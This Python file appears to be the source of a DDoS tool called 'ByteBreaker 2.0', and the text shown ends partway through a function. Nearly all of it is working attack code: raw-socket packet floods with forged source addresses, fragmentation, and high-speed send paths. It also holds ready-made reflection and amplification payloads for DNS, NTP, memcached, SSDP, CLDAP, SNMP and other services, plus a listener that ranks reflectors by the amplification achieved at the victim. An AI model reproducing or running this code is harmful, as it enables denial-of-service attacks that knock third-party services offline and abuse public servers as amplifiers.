#!/usr/bin/python3
# -*- coding: utf-8 -*-
# =====================================================================
#  ByteBreaker 2.0  —  CLI ONLY
#  Bano Seraf CLI Engine · NEXT LEVEL
#  Author : 34zY  ·  engine rebuilt by Venice
#
#  NEW vs 1.x
#   * Reflection / amplification engine (DNS NTP SSDP memcached CLDAP
#     SNMP mDNS WS-D NS chargen qotd tftp rip) with a raw reply
#     listener that measures the REAL amplification factor at the victim
#     and ranks reflectors live.
#   * TX ring (PACKET_TX_RING) + PACKET_QDISC_BYPASS send path.
#   * Token-bucket pacer, per-target weighted scheduling.
#   * Pre-flight probe: ICMP RTT, PMTU discovery, TCP port state.
#   * curses dashboard, JSON/CSV trace, JSON report, pause.
# =====================================================================
import os, sys, time, socket, struct, signal, re, pathlib, threading
import subprocess, multiprocessing as mp, json, select, shutil, mmap
import argparse, random, ctypes, ctypes.util, errno

IS_NT    = os.name == 'nt'
IS_LINUX = sys.platform.startswith('linux')
HAS_AF_PACKET = hasattr(socket, 'AF_PACKET')
HAS_CURSES = False
try:
    import curses
    HAS_CURSES = True
except Exception:
    pass

if IS_NT:
    try:
        ctypes.windll.kernel32.SetConsoleMode(
            ctypes.windll.kernel32.GetStdHandle(-11), 7)
    except Exception:
        pass
if sys.version_info >= (3, 7):
    try:
        sys.stdout.reconfigure(encoding='utf-8', errors='replace')
        sys.stderr.reconfigure(encoding='utf-8', errors='replace')
    except Exception:
        pass

MAX_THREADS      = 20000
MAX_PROCS        = 64
MAX_TARGETS      = 4096
MAX_FILE_SIZE    = 10 * 1024 * 1024
MIN_PACKET_SIZE  = 8
MAX_PACKET_SIZE  = 65507
DEFAULT_SIZE     = 1472
DEFAULT_PORT     = 80
DEFAULT_BATCH    = 64
MAX_BATCH        = 1024
FRAME_MEM_BUDGET = 2 << 20
STATS_INTERVAL   = 0.5
ALLOWED_EXTS     = ['.txt', '.list', '.conf']

SO_BINDTODEVICE  = 25
SO_SNDBUFFORCE   = 32
SO_MARK          = 36
MSG_DONTWAIT     = 0x40
SIOCGIFHWADDR    = 0x8927
SOL_PACKET       = 263
PACKET_TX_RING   = 13
PACKET_QDISC_BYPASS = 20
TP_STATUS_AVAILABLE    = 0
TP_STATUS_SEND_REQUEST = 1
TPACKET_HDRLEN   = 48

TCP_FIN, TCP_SYN, TCP_RST, TCP_PSH = 0x001, 0x002, 0x004, 0x008
TCP_ACK, TCP_URG, TCP_ECE, TCP_CWR = 0x010, 0x020, 0x040, 0x080
PROTO_NUM = {'icmp': 1, 'tcp': 6, 'udp': 17}
TCP_OPTS = b'\x02\x04\x05\xb4\x04\x02\x01\x03\x03\x07'   # MSS 1460, SACK, WS 7

ICMP_ECHO, ICMP_TS, ICMP_MASK = 8, 13, 17


class style():
    RED = '\033[31m'; GREEN = '\033[32m'; YELLOW = '\033[33m'
    BLUE = '\033[34m'; MAGENTA = '\033[35m'; CYAN = '\033[36m'
    WHITE = '\033[37m'; RESET = '\033[0m'; BOLD = '\033[1m'


def banner():
    print(style.BOLD + style.CYAN + r'''
  ____       _                       ____
 | __ ) ___ | |__   ___ _ __ _ __ _| __ ) _ __ ___  ___ _ __  ___
 |  _ \/ _ \| '_ \ / _ \ '__| '__| |  _ \| '__/ _ \/ _ \ '_ \/ __|
 | |_) | (_) | | | |  __/ |  | |  | |_) | | | (_) |  __/ | | \__ \
 |____/ \___/|_| |_|\___|_|  |_|  |____/|_|  \___/\___|_| |_|___/
    ''' + style.RESET + style.MAGENTA + r'''
    [ BANO SERAF CLI  ·  NEXT LEVEL ENGINE · v2.0 ]
    ''' + style.RESET + style.WHITE + r'''
-------------------------------------------------------------------
  ByteBreaker | RAW MULTI-PROC + AMPLIFICATION ENGINE | 34zY
-------------------------------------------------------------------''' + style.RESET)


# ====================================================================
#  rng  (xorshift32, ~10x faster than random module in hot loops)
# ====================================================================
class RNG:
    __slots__ = ('s',)

    def __init__(self, seed=None):
        if seed is None:
            seed = struct.unpack('!I', os.urandom(4))[0]
        self.s = (seed & 0xFFFFFFFF) or 0x9E3779B9

    def n(self):
        x = self.s
        x ^= (x << 13) & 0xFFFFFFFF
        x ^= x >> 17
        x ^= (x << 5) & 0xFFFFFFFF
        self.s = x & 0xFFFFFFFF
        return self.s

    def r(self, k):
        return self.n() % k


# ====================================================================
#  ctypes: sendmmsg
# ====================================================================
class _iovec(ctypes.Structure):
    _fields_ = [('iov_base', ctypes.c_void_p), ('iov_len', ctypes.c_size_t)]


class _msghdr(ctypes.Structure):
    _fields_ = [
        ('msg_name', ctypes.c_void_p), ('msg_namelen', ctypes.c_uint32),
        ('_p0', ctypes.c_uint32), ('msg_iov', ctypes.POINTER(_iovec)),
        ('msg_iovlen', ctypes.c_size_t), ('msg_control', ctypes.c_void_p),
        ('msg_controllen', ctypes.c_size_t), ('msg_flags', ctypes.c_int),
        ('_p1', ctypes.c_uint32),
    ]


class _mmsghdr(ctypes.Structure):
    _fields_ = [('msg_hdr', _msghdr), ('msg_len', ctypes.c_uint32),
                ('_p2', ctypes.c_uint32)]


def _load_sendmmsg():
    if not IS_LINUX or ctypes.sizeof(ctypes.c_void_p) != 8:
        return None
    try:
        lib = ctypes.CDLL(ctypes.util.find_library('c') or 'libc.so.6',
                          use_errno=True)
        fn = lib.sendmmsg
        fn.argtypes = [ctypes.c_int, ctypes.POINTER(_mmsghdr),
                       ctypes.c_uint, ctypes.c_int]
        fn.restype = ctypes.c_int
        return fn
    except Exception:
        return None


SENDMMSG = _load_sendmmsg()


# ====================================================================
#  checksum
# ====================================================================
def _fold(s):
    while s >> 16:
        s = (s & 0xFFFF) + (s >> 16)
    return ~s & 0xFFFF


def _sum_words(b):
    n = len(b) >> 1
    s = sum(struct.unpack('!%dH' % n, b[:n * 2])) if n else 0
    if len(b) & 1:
        s += b[-1] << 8
    return s


# ====================================================================
#  validation
# ====================================================================
def validate_ip(ip):
    if not ip or not isinstance(ip, str):
        return False
    ip = ip.strip()
    if len(ip) > 45:
        return False
    for c in ';&|`$()<>\\\n\r\t"\'{}':
        if c in ip:
            return False
    try:
        socket.inet_pton(socket.AF_INET, ip)
        return True
    except OSError:
        return False


def resolve_target(t):
    if not t:
        return None
    t = t.strip()
    if validate_ip(t):
        return t
    if len(t) > 253 or not re.match(r'^[A-Za-z0-9._-]+$', t):
        return None
    try:
        return socket.gethostbyname(t)
    except (socket.gaierror, OSError):
        return None


def validate_int(s, lo, hi):
    if s is None:
        return None
    s = str(s).strip()
    if not re.match(r'^\d+$', s):
        return None
    v = int(s)
    return v if lo <= v <= hi else None


def validate_file_path(p):
    if not p:
        return None
    try:
        path = pathlib.Path(p.strip()).resolve()
    except (OSError, RuntimeError, ValueError):
        return None
    if not path.is_file() or path.stat().st_size > MAX_FILE_SIZE:
        return None
    return str(path)


def read_target_file(path):
    with open(path, 'r', encoding='utf-8', errors='ignore') as f:
        raw = f.read(MAX_FILE_SIZE)
    out = []
    for line in raw.splitlines():
        line = line.strip()
        if not line or line.startswith('#'):
            continue
        ip = resolve_target(line)
        if ip and ip not in out:
            out.append(ip)
        if len(out) >= MAX_TARGETS:
            break
    return out


def expand_cidr(spec):
    if '/' not in spec:
        return [socket.inet_aton(spec)] if validate_ip(spec) else []
    net, _, bits = spec.partition('/')
    if not validate_ip(net):
        return []
    try:
        bits = int(bits)
    except ValueError:
        return []
    if not 0 <= bits <= 32:
        return []
    base = struct.unpack('!I', socket.inet_aton(net))[0]
    mask = (0xFFFFFFFF << (32 - bits)) & 0xFFFFFFFF if bits else 0
    start = base & mask
    count = min(1 << (32 - bits), 65536)
    return [struct.pack('!I', (start + i) & 0xFFFFFFFF) for i in range(count)]


def load_src_pool(src_range, src_file):
    out = []
    for spec in src_range or []:
        out.extend(expand_cidr(spec))
    if src_file:
        try:
            with open(src_file, 'r', encoding='utf-8', errors='ignore') as f:
                for line in f.read(MAX_FILE_SIZE).splitlines():
                    line = line.strip()
                    if line and not line.startswith('#'):
                        out.extend(expand_cidr(line))
        except OSError:
            pass
    if len(out) > (1 << 18):
        out = random.sample(out, 1 << 18)
    random.shuffle(out)
    return out


# ====================================================================
#  interface helpers
# ====================================================================
def _local_ip_for(dst):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect((dst, 9))
        return s.getsockname()[0]
    except OSError:
        return '0.0.0.0'
    finally:
        s.close()


def _iface_mac(ifname):
    try:
        import fcntl
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            info = fcntl.ioctl(s.fileno(), SIOCGIFHWADDR,
                               struct.pack('256s', ifname[:15].encode()))
            return info[18:24]
        finally:
            s.close()
    except Exception:
        return None


def _iface_ip(ifname):
    try:
        import fcntl
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            info = fcntl.ioctl(s.fileno(), 0x8915,
                               struct.pack('256s', ifname[:15].encode()))
            return socket.inet_ntoa(info[20:24])
        finally:
            s.close()
    except Exception:
        return None


def _iface_mtu(ifname):
    try:
        with open('/sys/class/net/%s/mtu' % ifname) as f:
            return int(f.read().strip())
    except (OSError, ValueError):
        return 1500


def _read_arp(ip):
    try:
        with open('/proc/net/arp') as f:
            for line in f.readlines()[1:]:
                p = line.split()
                if p and p[0] == ip and p[3] != '00:00:00:00:00:00':
                    return bytes(int(x, 16) for x in p[3].split(':'))
    except OSError:
        pass
    return None


def _gateway(ifname):
    try:
        with open('/proc/net/route') as f:
            for line in f.readlines()[1:]:
                p = line.split()
                if len(p) > 2 and p[0] == ifname and p[1] == '00000000':
                    return socket.inet_ntoa(struct.pack('<I', int(p[2], 16)))
    except OSError:
        pass
    return None


def resolve_mac(ifname, dst):
    mac = _read_arp(dst)
    if mac:
        return mac
    gw = _gateway(ifname)
    if gw:
        mac = _read_arp(gw)
        if mac:
            return mac
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.sendto(b'\0', (dst, 9))
    except OSError:
        pass
    finally:
        s.close()
    time.sleep(0.4)
    return _read_arp(dst) or (_read_arp(gw) if gw else None)


# ====================================================================
#  sockets
# ====================================================================
def _tune(s, cfg):
    if cfg['sndbuf']:
        for opt in (SO_SNDBUFFORCE if IS_LINUX else None, socket.SO_SNDBUF):
            if opt is None:
                continue
            try:
                s.setsockopt(socket.SOL_SOCKET, opt, cfg['sndbuf'])
                break
            except OSError:
                continue
    if cfg['iface'] and not IS_NT and not cfg['l2ok']:
        try:
            s.setsockopt(socket.SOL_SOCKET, SO_BINDTODEVICE,
                         cfg['iface'].encode())
        except OSError:
            pass
    if cfg['mark'] and IS_LINUX:
        try:
            s.setsockopt(socket.SOL_SOCKET, SO_MARK, cfg['mark'])
        except OSError:
            pass


def make_sock(cfg, dst, proto):
    if cfg['l2ok']:
        try:
            s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
            s.bind((cfg['iface'], 0))
            if cfg['qbypass']:
                try:
                    s.setsockopt(SOL_PACKET, PACKET_QDISC_BYPASS, 1)
                except OSError:
                    pass
            _tune(s, cfg)
            return s
        except OSError:
            return None
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_RAW, PROTO_NUM[proto])
        s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        _tune(s, cfg)
        s.connect((dst, 0))
        return s
    except OSError:
        return None


class Ring:
    """AF_PACKET TX ring (TPACKET_V1). Raises on any setup failure."""

    def __init__(self, iface, frame_size, blocks=2):
        if not IS_LINUX or not HAS_AF_PACKET:
            raise OSError('no af_packet')
        frame_size = max(2048, ((frame_size + 47) // 2048) * 2048)
        block_size = frame_size * 4
        self.fs = frame_size
        self.s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
        self.s.bind((iface, 0))
        try:
            self.s.setsockopt(SOL_PACKET, PACKET_QDISC_BYPASS, 1)
        except OSError:
            pass
        req = struct.pack('IIII', block_size, blocks, frame_size, 4 * blocks)
        self.s.setsockopt(SOL_PACKET, PACKET_TX_RING, req)
        self.size = block_size * blocks
        self.buf = mmap.mmap(self.s.fileno(), self.size,
                             mmap.MAP_SHARED, mmap.PROT_READ | mmap.PROT_WRITE)
        self.n = self.size // frame_size
        for i in range(self.n):
            struct.pack_into('Q', self.buf, i * self.fs, TP_STATUS_AVAILABLE)

    def frames(self):
        return self.n

    def put(self, i, frame):
        o = i * self.fs
        d = o + TPACKET_HDRLEN
        self.buf[d:d + len(frame)] = frame
        struct.pack_into('I', self.buf, o + 8, len(frame))
        struct.pack_into('Q', self.buf, o, TP_STATUS_SEND_REQUEST)

    def kick(self):
        self.s.send(b'')

    def pending(self):
        for i in range(self.n):
            if struct.unpack_from('Q', self.buf, i * self.fs)[0] == 0:
                return True
        return False

    def close(self):
        try:
            self.buf.close()
        except Exception:
            pass
        try:
            self.s.close()
        except Exception:
            pass


# ====================================================================
#  amplification payloads
# ====================================================================
def _p_dns(r):
    lab = bytes(97 + (r.n() % 26) for _ in range(8))
    q = b'\x08' + lab + b'\x03com\x00'
    return (struct.pack('!H', r.n() & 0xFFFF) +
            b'\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00' + q +
            b'\x00\xff\x00\x01' +
            b'\x00\x00\x29\x10\x00\x00\x00\x00\x00\x00\x00')


def _p_ntp(r):
    return b'\x17\x00\x03\x2a' + b'\x00' * 44


def _p_ssdp(r):
    return (b'M-SEARCH * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\n'
            b'MAN: "ssdp:discover"\r\nMX: 1\r\nST: ssdp:all\r\n\r\n')


def _p_memcached(r):
    return b'\x00\x00\x00\x00\x00\x01\x00\x00stats\r\n'


def _p_cldap(r):
    return (b'\x30\x25\x02\x01\x01\x63\x20\x04\x00\x0a\x01\x00\x0a\x01\x00'
            b'\x02\x01\x00\x02\x01\x00\x01\x01\x00\x87\x0bobjectclass0\x00')


def _p_snmp(r):
    rid = struct.pack('!I', r.n())
    return (b'\x30\x26\x02\x01\x01\x04\x06public\xa0\x19\x02\x04' + rid +
            b'\x02\x01\x00\x02\x01\x00\x30\x0b\x30\x09\x06\x05\x01\x03\x06'
            b'\x01\x02\x05\x00')


def _p_wsd(r):
    return (b'<?xml version="1.0" encoding="utf-8"?><soap:Envelope '
            b'xmlns:soap="http://www.w3.org/2003/05/soap-envelope" '
            b'xmlns:wsa="http://schemas.xmlsoap.org/ws/2004/08/addressing" '
            b'xmlns:wsd="http://schemas.xmlsoap.org/ws/2005/04/discovery">'
            b'<soap:Header><wsa:To>urn:schemas-xmlsoap-org:ws:2005:04:'
            b'discovery</wsa:To><wsa:Action>http://schemas.xmlsoap.org/ws/'
            b'2005/04/discovery/Probe</wsa:Action><wsa:MessageID>uuid:'
            b'00000000-0000-0000-0000-000000000000</wsa:MessageID>'
            b'</soap:Header><soap:Body><wsd:Probe/></soap:Body>'
            b'</soap:Envelope>')


def _p_mdns(r):
    return (struct.pack('!H', r.n() & 0xFFFF) + b'\x00\x00\x00\x01\x00\x00'
            b'\x00\x00\x00\x00' + b'\x05_http\x04_tcp\x05local\x00'
            b'\x00\x0c\x00\x01')


def _p_chargen(r):
    return b'\x00\x01'


def _p_qotd(r):
    return b'\x21\x0d\x0a'


def _p_tftp(r):
    return b'\x00\x01netascii\x00octet\x00'


def _p_rip(r):
    return b'\x01\x01\x00\x00' + b'\x00' * 16


AMP_SERVICES = {
    'dns':       (53,   _p_dns),
    'ntp':       (123,  _p_ntp),
    'ssdp':      (1900, _p_ssdp),
    'memcached': (11211, _p_memcached),
    'cldap':     (389,  _p_cldap),
    'snmp':      (161,  _p_snmp),
    'wsd':       (3702, _p_wsd),
    'mdns':      (5353, _p_mdns),
    'chargen':   (19,   _p_chargen),
    'qotd':      (17,   _p_qotd),
    'tftp':      (69,   _p_tftp),
    'rip':       (520,  _p_rip),
}


# ====================================================================
#  frame builders
# ====================================================================
def _l4(kind, l4len, port, flags, topts, window, payload, r, icmp_type):
    b = bytearray(l4len)
    if kind == 'icmp':
        b[0] = icmp_type
        doff = 16 if icmp_type == ICMP_TS else (12 if icmp_type == ICMP_MASK else 8)
        if payload:
            b[doff:doff + len(payload)] = payload[:max(0, l4len - doff)]
            b[doff + len(payload):] = os.urandom(max(0, l4len - doff - len(payload)))
        else:
            b[doff:] = os.urandom(max(0, l4len - doff))
        return b, {'csum': 2, 'id2': 4, 'seq2': 6}, _sum_words(bytes(b))
    if kind == 'udp':
        b[2:4] = struct.pack('!H', port)
        b[4:6] = struct.pack('!H', l4len)
        if payload:
            b[8:8 + len(payload)] = payload[:max(0, l4len - 8)]
            b[8 + len(payload):] = os.urandom(max(0, l4len - 8 - len(payload)))
        else:
            b[8:] = os.urandom(max(0, l4len - 8))
        return b, {'csum': 6, 'sport': 0}, _sum_words(bytes(b))
    b[2:4] = struct.pack('!H', port)
    doff = 5 + (len(topts) // 4)
    b[12] = (doff << 4) & 0xF0
    b[13] = flags & 0xFF
    b[14:16] = struct.pack('!H', window)
    b[16:18] = b'\x00\x00'
    if topts:
        b[20:20 + len(topts)] = topts
    b[20 + len(topts):] = os.urandom(max(0, l4len - 20 - len(topts)))
    return b, {'csum': 16, 'sport': 0, 'seq4': 4, 'ack4': 8}, _sum_words(bytes(b))


def build_slot(cfg, dst, kind, l4len, frag_i, nfrag, base, l2hdr, payload, r):
    topts = cfg['topts'] if kind == 'tcp' else b''
    l4, off, l4static = _l4(kind, l4len, cfg['port'], cfg['flags'], topts,
                            cfg['window'], payload, r, cfg['icmp_type'])
    if kind != 'icmp':
        l4static += _sum_words(struct.pack('!4sBBH', dst, 0,
                                           PROTO_NUM[kind], l4len))
    frag = 0
    if nfrag > 1:
        if frag_i < nfrag - 1:
            frag = 0x2000
        frag |= (frag_i * l4len) // 8
    elif cfg['df']:
        frag = 0x4000
    tot = 20 + l4len
    ip = bytearray(struct.pack('!BBHHHBBH4s4s', 0x45, cfg['tos'], tot, 0,
                               frag, cfg['ttl'], PROTO_NUM[kind], 0,
                               b'\0\0\0\0', dst))
    ips = _sum_words(bytes(ip))
    buf = bytearray(base + 20 + l4len)
    if base:
        buf[:base] = l2hdr
    buf[base:base + 20] = ip
    buf[base + 20:] = l4
    lay = {k: base + 20 + v for k, v in off.items()}
    lay['ip_id'] = base + 4
    lay['ip_ttl'] = base + 8
    lay['ip_csum'] = base + 10
    lay['ip_src'] = base + 12
    return {'buf': buf, 'lay': lay, 'ips': ips, 'l4s': l4static,
            'len': len(buf), 'kind': kind}


def build_slots(cfg, dst, nslots):
    if isinstance(dst, str):
        dst = socket.inet_aton(dst)
    base = 14 if cfg['l2ok'] else 0
    l2hdr = (cfg['mac'] + cfg['src_mac'] + b'\x08\x00') if base else b''
    nfrag, kinds, r = cfg['nfrag'], cfg['mix'], cfg['rng']
    payloads = cfg['amp_payloads']
    slots = []
    for i in range(nslots):
        dg, frag_i = divmod(i, nfrag)
        kind = kinds[dg % len(kinds)]
        pl = None
        if payloads:
            pl = payloads[(dg // len(kinds)) % len(payloads)](r)
        slots.append(build_slot(cfg, dst, kind, cfg['sizes'][kind],
                                frag_i, nfrag, base, l2hdr, pl, r))
    return slots


# ====================================================================
#  sender
# ====================================================================
def _hot(sock, ctx, stop, batch, pace, ctr):
    bufs, lay, ips, l4s, srcs = (ctx['bufs'], ctx['lay'], ctx['ips'],
                                 ctx['l4s'], ctx['srcs'])
    msgs, lens, rng = ctx['msgs'], ctx['lens'], ctx['rng']
    spoof, nfrag, csum_on = ctx['spoof'], ctx['nfrag'], ctx['csum_on']
    sendmmsg, fd, pack = ctx['sendmmsg'], sock.fileno(), struct.pack_into
    ttlbase, jit = ctx['ttl'], ctx['jitter']
    ack_rand = ctx['ack_rand']
    ns = len(srcs)
    ipid = rng.n() & 0xFFFF
    si = rng.r(ns) if ns else 0
    sport = rng.n() & 0xFFFF
    seq = rng.n()
    sent = last = errs = 0
    pps, burst = pace
    credit = float(burst)
    tprev = time.monotonic()
    steps = range(batch)

    while not stop.is_set():
        if pps:
            now = time.monotonic()
            credit += (now - tprev) * pps
            tprev = now
            if credit > burst:
                credit = burst
            if credit < 1.0:
                time.sleep(min(0.001, (1.0 - credit) / pps))
                continue
            nsend = batch if credit >= batch else int(credit)
            credit -= nsend
            steps = range(nsend)
        else:
            steps = range(batch)

        for i in steps:
            b = bufs[i]; o = lay[i]
            if nfrag == 1 or i % nfrag == 0:
                ipid = (ipid + 1) & 0xFFFF
            if spoof:
                si += 1
                if si >= ns:
                    si = 0
                s = srcs[si]
                pack('!4s', b, o['ip_src'], s)
                s1 = (s[0] << 8) | s[1]
                s2 = (s[2] << 8) | s[3]
            else:
                s1 = ctx['s1']; s2 = ctx['s2']
            extra = 0
            if jit:
                d = rng.r(jit * 2 + 1) - jit
                if d:
                    ttl = ttlbase + d
                    if ttl < 1:
                        ttl = 1; d = 1 - ttlbase
                    elif ttl > 255:
                        ttl = 255; d = 255 - ttlbase
                    pack('!B', b, o['ip_ttl'], ttl)
                    extra = (d << 8) & 0xFFFF
            pack('!H', b, o['ip_id'], ipid)
            pack('!H', b, o['ip_csum'], _fold(ips[i] + extra + ipid + s1 + s2))
            if 'sport' in o:
                sport = (sport + 0x1F) & 0xFFFF
                pack('!H', b, o['sport'], sport)
            if 'seq4' in o:
                seq = (seq + 0x7A69) & 0xFFFFFFFF
                pack('!I', b, o['seq4'], seq)
                if ack_rand:
                    ack = rng.n()
                    pack('!I', b, o['ack4'], ack)
                    a1, a2 = ack >> 16, ack & 0xFFFF
                else:
                    a1 = a2 = 0
                if csum_on:
                    pack('!H', b, o['csum'],
                         _fold(l4s[i] + s1 + s2 + sport + (seq >> 16) +
                               (seq & 0xFFFF) + a1 + a2) or 0xFFFF)
            elif 'id2' in o:
                pack('!H', b, o['id2'], sport & 0xFFFF)
                pack('!H', b, o['seq2'], seq & 0xFFFF)
                pack('!H', b, o['csum'],
                     _fold(l4s[i] + (sport & 0xFFFF) + (seq & 0xFFFF)) or 0xFFFF)
            elif csum_on:
                pack('!H', b, o['csum'],
                     _fold(l4s[i] + s1 + s2 + sport) or 0xFFFF)

        if sendmmsg:
            for i in steps:
                msgs[i].msg_len = lens[i]
            r = sendmmsg(fd, msgs, len(steps), MSG_DONTWAIT)
        else:
            r = 0
            for i in steps:
                try:
                    r += sock.send(bufs[i])
                except OSError as e:
                    if e.errno in (errno.EAGAIN, errno.ENOBUFS):
                        errs += 1
                        break
                    raise
        if r > 0:
            sent += r
            if sent - last >= 128:
                ctr(sent - last, 0); last = sent
        elif r < 0:
            e = ctypes.get_errno()
            if e in (errno.EBADF, errno.ENOTSOCK):
                raise OSError(e, 'dead')
            errs += 1
            time.sleep(0.0003)
        else:
            errs += 1
            time.sleep(0.0003)
    ctr(sent - last, errs)


def _hot_ring(ring, ctx, stop, batch, pace, ctr):
    bufs, lay, ips, l4s, srcs = (ctx['bufs'], ctx['lay'], ctx['ips'],
                                 ctx['l4s'], ctx['srcs'])
    rng = ctx['rng']
    spoof, nfrag, csum_on = ctx['spoof'], ctx['nfrag'], ctx['csum_on']
    pack = struct.pack_into
    ttlbase, jit, ack_rand = ctx['ttl'], ctx['jitter'], ctx['ack_rand']
    ns = len(srcs)
    nfr = ring.frames()
    batch = min(batch, nfr // 2) or 1
    ipid = rng.n() & 0xFFFF
    si = rng.r(ns) if ns else 0
    sport = rng.n() & 0xFFFF
    seq = rng.n()
    sent = last = errs = 0
    pps, burst = pace
    credit = float(burst)
    tprev = time.monotonic()
    steps = range(batch)

    while not stop.is_set():
        if not ring.pending():
            time.sleep(0.0002)
            continue
        if pps:
            now = time.monotonic()
            credit += (now - tprev) * pps
            tprev = now
            if credit > burst:
                credit = burst
            if credit < 1.0:
                time.sleep(min(0.001, (1.0 - credit) / pps))
                continue
            nsend = batch if credit >= batch else int(credit)
            credit -= nsend
            steps = range(nsend)
        else:
            steps = range(batch)

        for i in steps:
            b = bufs[i]; o = lay[i]
            if nfrag == 1 or i % nfrag == 0:
                ipid = (ipid + 1) & 0xFFFF
            if spoof:
                si += 1
                if si >= ns:
                    si = 0
                s = srcs[si]
                pack('!4s', b, o['ip_src'], s)
                s1 = (s[0] << 8) | s[1]
                s2 = (s[2] << 8) | s[3]
            else:
                s1 = ctx['s1']; s2 = ctx['s2']
            extra = 0
            if jit:
                d = rng.r(jit * 2 + 1) - jit
                if d:
                    ttl = ttlbase + d
                    if ttl < 1:
                        ttl = 1; d = 1 - ttlbase
                    elif ttl > 255:
                        ttl = 255; d = 255 - ttlbase
                    pack('!B', b, o['ip_ttl'], ttl)
                    extra = (d << 8) & 0xFFFF
            pack('!H', b, o['ip_id'], ipid)
            pack('!H', b, o['ip_csum'], _fold(ips[i] + extra + ipid + s1 + s2))
            if 'sport' in o:
                sport = (sport + 0x1F) & 0xFFFF
                pack('!H', b, o['sport'], sport)
            if 'seq4' in o:
                seq = (seq + 0x7A69) & 0xFFFFFFFF
                pack('!I', b, o['seq4'], seq)
                a1 = a2 = 0
                if ack_rand:
                    ack = rng.n()
                    pack('!I', b, o['ack4'], ack)
                    a1, a2 = ack >> 16, ack & 0xFFFF
                if csum_on:
                    pack('!H', b, o['csum'],
                         _fold(l4s[i] + s1 + s2 + sport + (seq >> 16) +
                               (seq & 0xFFFF) + a1 + a2) or 0xFFFF)
            elif 'id2' in o:
                pack('!H', b, o['id2'], sport & 0xFFFF)
                pack('!H', b, o['seq2'], seq & 0xFFFF)
                pack('!H', b, o['csum'],
                     _fold(l4s[i] + (sport & 0xFFFF) + (seq & 0xFFFF)) or 0xFFFF)
            elif csum_on:
                pack('!H', b, o['csum'],
                     _fold(l4s[i] + s1 + s2 + sport) or 0xFFFF)
        try:
            for i in steps:
                ring.put(i, bufs[i])
            ring.kick()
            sent += len(steps)
            if sent - last >= 128:
                ctr(sent - last, 0); last = sent
        except (OSError, ValueError):
            errs += 1
            time.sleep(0.0005)
    ctr(sent - last, errs)


# ====================================================================
#  reply listener (amplification feedback)
# ====================================================================
def listener_main(cfg, stop_mp, victim_packed, refl_map, shared_amp):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_UDP)
        s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        s.setblocking(False)
    except OSError as e:
        shared_amp[0] = -1
        return
    stop = threading.Event()

    def watch():
        while not stop_mp.is_set():
            time.sleep(0.2)
        stop.set()

    threading.Thread(target=watch, daemon=True).start()
    pkt = 0
    byts = 0
    last = time.monotonic()
    while not stop.is_set():
        try:
            r, _, _ = select.select([s], [], [], 0.2)
        except (OSError, ValueError):
            break
        if not r:
            continue
        for _ in range(256):
            try:
                data = s.recv(65535)
            except OSError as e:
                if e.errno in (errno.EAGAIN, errno.EWOULDBLOCK):
                    break
                raise
            if len(data) < 28:
                continue
            ihl = (data[0] & 0x0F) * 4
            if ihl < 20 or len(data) < ihl + 8:
                continue
            if data[9] != 17:
                continue
            if data[16:20] != victim_packed:
                continue
            src = data[12:16]
            idx = refl_map.get(src, -1)
            pkt += 1
            byts += len(data)
            if idx >= 0:
                shared_amp[idx + 1] += len(data)
            if pkt >= 512:
                now = time.monotonic()
                if now - last >= 0.2:
                    shared_amp[0] += pkt
                    shared_amp[-2] += byts
                    pkt = byts = 0
                    last = now
    if pkt:
        shared_amp[0] += pkt
        shared_amp[-2] += byts
    try:
        s.close()
    except OSError:
        pass


# ====================================================================
#  worker
# ====================================================================
def worker_main(cfg, stop_mp, pkts, errs, widx):
    stop = threading.Event()
    per = cfg['threads'] * len(cfg['targets'])
    base_slot = widx * per

    def watch():
        while not stop_mp.is_set():
            time.sleep(0.2)
        stop.set()

    threading.Thread(target=watch, daemon=True).start()

    if cfg['pin'] and hasattr(os, 'sched_setaffinity'):
        try:
            os.sched_setaffinity(0, {widx % (os.cpu_count() or 1)})
        except OSError:
            pass
    if cfg['nice']:
        try:
            os.nice(cfg['nice'])
        except OSError:
            pass

    ths = []
    for ti, ip in enumerate(cfg['targets']):
        for k in range(cfg['threads']):
            tid = base_slot + ti * cfg['threads'] + k
            t = threading.Thread(target=_thread,
                                 args=(cfg, ip, stop, pkts, errs, tid),
                                 daemon=True)
            ths.append(t)
            t.start()
    for t in ths:
        t.join()


def _thread(cfg, ip, stop, pkts, errs, tid):
    proto = cfg['mix'][0]
    pace = (cfg['pps_per_thread'], max(1, cfg['batch']))
    rng = RNG()
    sock = None
    ring = None

    def ctr(n, e):
        if n:
            pkts[tid] += n
        if e:
            errs[tid] += e

    def setup():
        nonlocal sock, ring
        if cfg['use_ring']:
            try:
                ring = Ring(cfg['iface'], 20 + 14 + cfg['sizes'][proto] + 64)
                return True
            except (OSError, ValueError, AttributeError):
                ring = None
        sock = make_sock(cfg, ip, proto)
        return sock is not None

    if not setup():
        _ping_fallback(cfg, ip, stop, pkts, tid)
        return

    slots = build_slots(cfg, ip, cfg['batch'])
    bufs = [sl['buf'] for sl in slots]
    views = [(ctypes.c_char * len(b)).from_buffer(b) for b in bufs]

    if ring is None:
        batch = cfg['batch']
        iovs = (_iovec * batch)()
        msgs = (_mmsghdr * batch)()
        for i in range(batch):
            iovs[i].iov_base = ctypes.addressof(views[i])
            iovs[i].iov_len = slots[i]['len']
            msgs[i].msg_hdr.msg_iov = ctypes.cast(
                ctypes.byref(iovs) + i * ctypes.sizeof(_iovec),
                ctypes.POINTER(_iovec))
            msgs[i].msg_hdr.msg_iovlen = 1
            msgs[i].msg_len = slots[i]['len']
    else:
        msgs = None

    srcs = cfg['srcs']
    if srcs:
        s1 = (srcs[0][0] << 8) | srcs[0][1]
        s2 = (srcs[0][2] << 8) | srcs[0][3]
    else:
        loc = socket.inet_aton(_local_ip_for(ip))
        s1 = (loc[0] << 8) | loc[1]
        s2 = (loc[2] << 8) | loc[3]
        for sl, b in zip(slots, bufs):
            b[sl['lay']['ip_src']:sl['lay']['ip_src'] + 4] = loc

